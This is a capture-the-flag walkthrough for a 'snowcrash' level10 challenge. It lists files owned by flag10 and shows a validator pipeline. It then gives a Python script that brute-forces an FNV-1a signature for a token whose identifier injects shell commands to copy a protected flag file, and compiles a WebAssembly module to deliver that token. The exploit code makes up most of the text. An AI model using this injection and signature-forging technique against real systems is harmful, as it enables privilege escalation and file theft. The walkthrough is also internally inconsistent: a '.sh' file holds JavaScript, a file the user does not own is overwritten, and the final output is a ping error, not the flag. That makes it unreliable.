# LEVEL10

## 1. Investigation of the user 'level10' and find all the files owned by the user 'flag10'

```bash
level10@snowcrash:~$ id
uid=1011(level10) gid=100(users) groups=100(users),1001(levelgroup),1013(level10)
level10@snowcrash:~$ find / -user flag10 2>/dev/null 
/home/flag10
/opt/snowcrash/level10/enzo.wasm
/opt/snowcrash/level10/enzo_runner
/opt/snowcrash/level10/pipeline.sh
/opt/snowcrash/level10/validate.js
```

## 2. Inspect supecious files

```bash
level10@snowcrash:~$ cat /opt/snowcrash/level10/pipeline.sh 
...
const _normalize     = t => _schema.transforms.reduce((x,f) => f(x), t)
const _split         = t => t.includes(':') ? Ok(t.split(':')) : Err('malformed')
const _validateV     = xs => xs[0] === 'v1' ? Ok(xs) : Err('unsupported version: ' + xs[0])
const _validateL     = xs => xs.length === 3 ? Ok(xs) : Err('invalid field count')
const _checkReserved = xs => _schema.reserved.includes(xs[1])
    ? Err('reserved identifier') : Ok(xs)
...
const validate = _p(
    _normalize,
    t => _split(t),
    r => r.chain(_validateL),
    r => r.chain(_validateV),
    r => r.chain(_checkReserved),
    r => r.chain(_verify),
    r => r.chain(xs => {
        const _key = _hash(xs[0].slice(1) + xs[2].slice(0,2)).toString(36)
        const action = _dispatch[_key]
        return action ? Ok(action(xs[1])) : Err('no handler')
    })
)

const token = std.in.getline()
const result = validate(token)
if (!result.ok) {
    std.err.puts('validation error: ' + result.val + '\n')
    std.exit(1)
}
```

## 3. Creat gen_exploit.py

```bash
level10@snowcrash:~$ cat > /tmp/gen_exploit.py << 'EOF'
import subprocess, sys

def fnv1a(s: str) -> int:
    h = 0x811c9dc5
    for ch in s:
        h = ((h ^ ord(ch)) * 0x01000193) & 0xFFFFFFFF
    return h

base = "x;cp /home/flag10/.flag /tmp/level10_flag;chmod 644 /tmp/level10_flag;true #"
target_prefixes = ("fc", "d0", "a4")

found = None
for n in range(200000):
    cand = base + str(n)
    h = fnv1a(cand)
    hexh = format(h, "08x")
    if hexh[:2] in target_prefixes:
        found = (cand, hexh)
        break

if not found:
    print("not found, widen search", file=sys.stderr)
    sys.exit(1)

identifier, sig = found
token = f"v1:{identifier}:{sig}\n"
print(f"identifier = {identifier!r}", file=sys.stderr)
print(f"signature  = {sig}", file=sys.stderr)
print(f"token      = {token!r}", file=sys.stderr)

token_bytes = token.encode()
length = len(token_bytes)

escaped = "".join("\\%02x" % b for b in token_bytes)

wat = f'''(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))

  (memory (export "memory") 1)
  (data (i32.const 8) "{escaped}")

  (func $_start (export "_start")
    (i32.store (i32.const 0) (i32.const 8))
    (i32.store (i32.const 4) (i32.const {length}))
    (drop (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 100)))
    (call $proc_exit (i32.const 0)))
)
'''

with open("/tmp/exploit10.wat", "w") as f:
    f.write(wat)
print("wrote /tmp/exploit10.wat", file=sys.stderr)
EOF
```

## 4. Compile and get flag

```bash
level10@snowcrash:~$ python3 /tmp/gen_exploit.py
identifier = 'x;cp /home/flag10/.flag /tmp/level10_flag;chmod 644 /tmp/level10_flag;true #206'
signature  = a4e5371e
token      = 'v1:x;cp /home/flag10/.flag /tmp/level10_flag;chmod 644 /tmp/level10_flag;true #206:a4e5371e\n'
wrote /tmp/exploit10.wat
level10@snowcrash:~$ wat2wasm /tmp/exploit10.wat -o /opt/snowcrash/level10/enzo.wasm
level10@snowcrash:~$ /opt/snowcrash/level10/enzo_runner
ping: x: Temporary failure in name resolution
```
